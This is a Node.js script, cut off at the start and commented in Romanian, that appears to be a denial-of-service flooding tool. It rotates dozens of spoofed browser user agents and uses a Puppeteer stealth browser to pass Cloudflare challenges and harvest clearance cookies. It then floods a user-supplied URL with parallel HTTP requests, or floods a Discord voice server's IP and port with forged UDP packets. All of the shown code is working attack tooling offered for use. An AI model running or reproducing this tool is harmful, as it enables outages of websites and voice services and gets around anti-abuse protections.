  "Mozilla/5.0 (Macintosh; Intel Mac OS X 11_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.6 Safari/605.1.15",
  // Safari iPhone extra
  "Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1",
  "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
  "Mozilla/5.0 (iPhone; CPU iPhone OS 16_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.7 Mobile/15E148 Safari/604.1",
  "Mozilla/5.0 (iPhone; CPU iPhone OS 16_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.2 Mobile/15E148 Safari/604.1",
  "Mozilla/5.0 (iPhone; CPU iPhone OS 16_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.1 Mobile/15E148 Safari/604.1",
  "Mozilla/5.0 (iPhone; CPU iPhone OS 15_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.7 Mobile/15E148 Safari/604.1",
  "Mozilla/5.0 (iPhone; CPU iPhone OS 15_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.6 Mobile/15E148 Safari/604.1",
  "Mozilla/5.0 (iPhone; CPU iPhone OS 15_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.5 Mobile/15E148 Safari/604.1",
  "Mozilla/5.0 (iPhone; CPU iPhone OS 14_8 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1 Mobile/15E148 Safari/604.1",
  "Mozilla/5.0 (iPhone; CPU iPhone OS 14_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1 Mobile/15E148 Safari/604.1",
  // Safari iPad extra
  "Mozilla/5.0 (iPad; CPU OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1",
  "Mozilla/5.0 (iPad; CPU OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
  "Mozilla/5.0 (iPad; CPU OS 16_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.7 Mobile/15E148 Safari/604.1",
  "Mozilla/5.0 (iPad; CPU OS 16_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.3 Mobile/15E148 Safari/604.1",
  "Mozilla/5.0 (iPad; CPU OS 15_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.7 Mobile/15E148 Safari/604.1",
  "Mozilla/5.0 (iPad; CPU OS 15_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.6 Mobile/15E148 Safari/604.1",
  "Mozilla/5.0 (iPad; CPU OS 14_8 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1 Mobile/15E148 Safari/604.1",
  // Edge extra
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36 Edg/121.0.0.0",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36 Edg/119.0.0.0",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36 Edg/118.0.0.0",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0.0.0 Safari/537.36 Edg/117.0.0.0",
  "Mozilla/5.0 (Windows NT 11.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36 Edg/122.0.0.0",
  "Mozilla/5.0 (Windows NT 11.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36 Edg/121.0.0.0",
  "Mozilla/5.0 (Windows NT 11.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36 Edg/123.0.0.0",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36 Edg/122.0.0.0",
  "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36 EdgA/124.0.0.0",
  "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 EdgiOS/124.0.0.0 Mobile/15E148 Safari/604.1",
  // Opera extra
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36 OPR/107.0.0.0",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36 OPR/106.0.0.0",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 OPR/106.0.0.0",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36 OPR/108.0.0.0",
  "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36 OPR/79.0.0.0",
  // Samsung Browser extra
  "Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) SamsungBrowser/25.0 Chrome/124.0.0.0 Mobile Safari/537.36",
  "Mozilla/5.0 (Linux; Android 13; SM-A546B) AppleWebKit/537.36 (KHTML, like Gecko) SamsungBrowser/24.0 Chrome/124.0.0.0 Mobile Safari/537.36",
  "Mozilla/5.0 (Linux; Android 12; SM-G990B) AppleWebKit/537.36 (KHTML, like Gecko) SamsungBrowser/23.0 Chrome/123.0.0.0 Mobile Safari/537.36",
  "Mozilla/5.0 (Linux; Android 11; SM-G981B) AppleWebKit/537.36 (KHTML, like Gecko) SamsungBrowser/22.0 Chrome/122.0.0.0 Mobile Safari/537.36",
  "Mozilla/5.0 (Linux; Android 13; SM-F946B) AppleWebKit/537.36 (KHTML, like Gecko) SamsungBrowser/24.0 Chrome/124.0.0.0 Mobile Safari/537.36",
  // Brave (same UA as Chrome)
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36 Brave/1.65",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36 Brave/1.64",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36 Brave/1.65",
  "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36 Brave/1.65",
  // Vivaldi
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36 Vivaldi/6.7",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36 Vivaldi/6.5",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36 Vivaldi/6.7",
  "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36 Vivaldi/6.7",
  // Chrome on Android tablets
  "Mozilla/5.0 (Linux; Android 13; SM-X900) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Linux; Android 12; SM-T870) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Linux; Android 13; Redmi Pad) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Linux; Android 12; Lenovo TB-X606F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
  // Chrome 130
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 11.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
  "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Linux; Android 14; Pixel 9 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Mobile Safari/537.36",
  "Mozilla/5.0 (Linux; Android 14; Pixel 9) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Mobile Safari/537.36",
  // Firefox 126-130
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:126.0) Gecko/20100101 Firefox/126.0",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:127.0) Gecko/20100101 Firefox/127.0",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:129.0) Gecko/20100101 Firefox/129.0",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:130.0) Gecko/20100101 Firefox/130.0",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_0; rv:130.0) Gecko/20100101 Firefox/130.0",
  "Mozilla/5.0 (X11; Linux x86_64; rv:130.0) Gecko/20100101 Firefox/130.0",
  // Chrome 125-129
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Mobile Safari/537.36",
  "Mozilla/5.0 (Linux; Android 14; Pixel 9 Pro XL) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Mobile Safari/537.36"
];

function randomUA() {
  return USER_AGENTS[Math.floor(Math.random() * USER_AGENTS.length)];
}

// Obtine cookies CF prin Puppeteer stealth si le returneaza ca string
async function getCFCookies(target) {
  if (!puppeteerExtra) {
    console.log("  [CF] puppeteer-extra nu e instalat. Ruleaza: npm install puppeteer-extra puppeteer-extra-plugin-stealth puppeteer");
    return "";
  }
  console.log("  [CF] Pornesc browser pentru bypass Cloudflare...");
  let browser;
  try {
    browser = await puppeteerExtra.launch({
      headless: "new",
      args: [
        "--no-sandbox",
        "--disable-setuid-sandbox",
        "--disable-blink-features=AutomationControlled",
        "--disable-infobars",
        "--window-size=1920,1080",
      ],
      ignoreHTTPSErrors: true,
    });
    const page = await browser.newPage();
    await page.setViewport({ width: 1920, height: 1080 });
    await page.setUserAgent(randomUA());
    await page.goto(target, { waitUntil: "networkidle2", timeout: 30000 });
    // Asteapta sa treaca CF challenge (max 15s)
    await page.waitForFunction(
      () => !document.title.includes("Just a moment"),
      { timeout: 15000 }
    ).catch(() => {});
    const cookies = await page.cookies();
    const cookieStr = cookies.map((c) => `${c.name}=${c.value}`).join("; ");
    console.log(`  [CF] Bypass reusit. Cookies obtinute: ${cookies.length}`);
    return cookieStr;
  } catch (e) {
    console.log(`  [CF] Eroare bypass: ${e.message}`);
    return "";
  } finally {
    if (browser) await browser.close();
  }
}

function sendRequest(target, index, retries = 2, cfCookies = "") {
  return new Promise((resolve) => {
    let lib, hostname, port, path;

    if (target.startsWith("http://") || target.startsWith("https://")) {
      const parsed = new URL(target);
      lib = target.startsWith("https") ? https : http;
      hostname = parsed.hostname;
      port = parsed.port ? parseInt(parsed.port) : (target.startsWith("https") ? 443 : 80);
      path = (parsed.pathname || "/") + (parsed.search || "");
    } else {
      const colonIdx = target.lastIndexOf(":");
      hostname = colonIdx > -1 ? target.slice(0, colonIdx) : target;
      port = colonIdx > -1 ? parseInt(target.slice(colonIdx + 1)) : 80;
      path = "/";
      lib = http;
    }

    const attempt = (remaining) => {
      // Agent nou per attempt — evita reutilizarea socket-urilor
      const agent = new lib.Agent({ keepAlive: false });

      const options = {
        hostname,
        port,
        path,
        method: "GET",
        agent,
        headers: {
          "User-Agent": randomUA(),
          "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
          "Accept-Language": "en-US,en;q=0.9",
          "Accept-Encoding": "gzip, deflate, br",
          "Connection": "close",
          "Upgrade-Insecure-Requests": "1",
          "Sec-Fetch-Dest": "document",
          "Sec-Fetch-Mode": "navigate",
          "Sec-Fetch-Site": "none",
          "Sec-Fetch-User": "?1",
          "Sec-CH-UA": '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',
          "Sec-CH-UA-Mobile": "?0",
          "Sec-CH-UA-Platform": '"Windows"',
          "Cache-Control": "max-age=0",
          "DNT": "1",
          ...(cfCookies ? { "Cookie": cfCookies } : {}),
        },
      };

      let resolved = false;

      const req = lib.request(options, (res) => {
        res.resume();
        res.on("end", () => {
          if (!resolved) {
            resolved = true;
            console.log(`  [${index}] Status: ${res.statusCode}`);
            resolve({ success: true, status: res.statusCode });
          }
        });
        res.on("error", () => {
          if (!resolved) {
            resolved = true;
            if (remaining > 1) {
              setTimeout(() => attempt(remaining - 1), 500);
            } else {
              console.log(`  [${index}] Eroare raspuns`);
              resolve({ success: false, error: "response error" });
            }
          }
        });
      });

      req.on("error", (err) => {
        if (!resolved) {
          resolved = true;
          agent.destroy();
          if (remaining > 1) {
            attempt(remaining - 1);
          } else {
            resolve({ success: false, error: err.message });
          }
        }
      });

      req.setTimeout(12000, () => {
        if (!resolved) {
          resolved = true;
          req.destroy();
          agent.destroy();
          if (remaining > 1) {
            attempt(remaining - 1);
          } else {
            resolve({ success: false, error: "timeout" });
          }
        }
      });

      req.end();
    };

    attempt(retries);
  });
}

// Trimite pachete UDP catre IP:port (Discord RTC/Voice)
function sendUDP(hostname, port, index) {
  return new Promise((resolve) => {
    const socket = dgram.createSocket("udp4");

    // Pachet care imita Discord RTC IP discovery (primii 74 bytes)
    const payload = Buffer.alloc(74);
    payload.writeUInt16BE(0x0001, 0); // type: request
    payload.writeUInt16BE(70, 2);     // length
    payload.writeUInt32BE(0x01020304, 4); // SSRC random
    // restul sunt zerouri (adresa IP + port placeholder)

    socket.send(payload, 0, payload.length, port, hostname, (err) => {
      if (err) {
        socket.close();
        resolve({ success: false, error: err.message });
        return;
      }
      console.log(`  [${index}] UDP trimis -> ${hostname}:${port}`);
      socket.close();
      resolve({ success: true });
    });

    socket.on("error", (err) => {
      socket.close();
      resolve({ success: false, error: err.message });
    });
  });
}

async function main() {
  const RED = "\x1b[38;2;139;0;0m";
  const RESET = "\x1b[0m";
  console.log(RED + `
 ██ ▄█▀ ██▓ ██▓     ██▓      ██████▓██   ██▓  ██████ 
 ██▄█▒ ▓██▒▓██▒    ▓██▒    ▒██    ▒ ▒██  ██▒▒██    ▒ 
▓███▄░ ▒██▒▒██░    ▒██░    ░ ▓██▄    ▒██ ██░░ ▓██▄   
▓██ █▄ ░██░▒██░    ▒██░      ▒   ██▒ ░ ▐██▓░  ▒   ██▒
▒██▒ █▄░██░░██████▒░██████▒▒██████▒▒ ░ ██▒▓░▒██████▒▒
▒ ▒▒ ▓▒░▓  ░ ▒░▓  ░░ ▒░▓  ░▒ ▒▓▒ ▒ ░  ██▒▒▒ ▒ ▒▓▒ ▒ ░
░ ░▒ ▒░ ▒ ░░ ░ ▒  ░░ ░ ▒  ░░ ░▒  ░ ░▓██ ░▒░ ░ ░▒  ░ ░
░ ░░ ░  ▒ ░  ░ ░     ░ ░   ░  ░  ░  ▒ ▒ ░░  ░  ░  ░  
░  ░    ░      ░  ░    ░  ░      ░  ░ ░           ░  
                                    ░ ░               
` + RESET);

  const modeInput = await ask("Mod (1 = HTTP/HTTPS, 2 = UDP Discord RTC): ");
  const mode = parseInt(modeInput, 10);
  if (mode !== 1 && mode !== 2) {
    console.log("Mod invalid.");
    rl.close();
    return;
  }

  let url = "";
  let udpHost = "";
  let udpPort = 0;

  if (mode === 1) {
    url = await ask("URL sau IP:port: ");
    if (
      !url.startsWith("http://") &&
      !url.startsWith("https://") &&
      !/^\d{1,3}(\.\d{1,3}){3}(:\d+)?$/.test(url)
    ) {
      console.log("Target invalid.");
      rl.close();
      return;
    }
  } else {
    const ipport = await ask("IP:Port Discord Voice (ex: 206.144.152.111:50004): ");
    const colonIdx = ipport.lastIndexOf(":");
    if (colonIdx === -1) {
      console.log("Format invalid. Foloseste IP:Port");
      rl.close();
      return;
    }
    udpHost = ipport.slice(0, colonIdx);
    udpPort = parseInt(ipport.slice(colonIdx + 1));
    if (!udpHost || isNaN(udpPort)) {
      console.log("IP sau port invalid.");
      rl.close();
      return;
    }
  }

  const countInput = await ask("Numar de pachete: ");
  const count = parseInt(countInput, 10);
  if (isNaN(count) || count < 1) {
    console.log("Numar invalid.");
    rl.close();
    return;
  }

  const threadsInput = await ask("Numar de threaduri (paralel): ");
  const threads = parseInt(threadsInput, 10);
  if (isNaN(threads) || threads < 1) {
    console.log("Numar de threaduri invalid.");
    rl.close();
    return;
  }

  let cfCookies = "";
  if (mode === 1) {
    const cfInput = await ask("Bypass Cloudflare? (y/n): ");
    if (cfInput.trim().toLowerCase() === "y") {
      rl.close();
      cfCookies = await getCFCookies(url);
    } else {
      rl.close();
    }
  } else {
    rl.close();
  }

  const target = mode === 1 ? url : `${udpHost}:${udpPort}`;
  console.log(`\nTrimit ${count} pachete catre: ${target} (${threads} in paralel)\n`);

  let ok = 0;
  let fail = 0;
  let sent = 0;
  let finished = 0;

  await new Promise((done) => {
    function launch() {
      while (sent - finished < threads && sent < count) {
        const i = ++sent;
        const job = mode === 1
          ? sendRequest(url, i, 2, cfCookies)
          : sendUDP(udpHost, udpPort, i);
        job.then((result) => {
          if (result.success) ok++;
          else fail++;
          finished++;
          if (finished === count) done();
          else launch();
        });
      }
    }
    launch();
  });

  console.log(`\nRezultat:`);
  console.log(`Trimise:   ${count}`);
  console.log(`Succese:   ${ok}`);
  console.log(`Esecuri:   ${fail}`);
}

main();
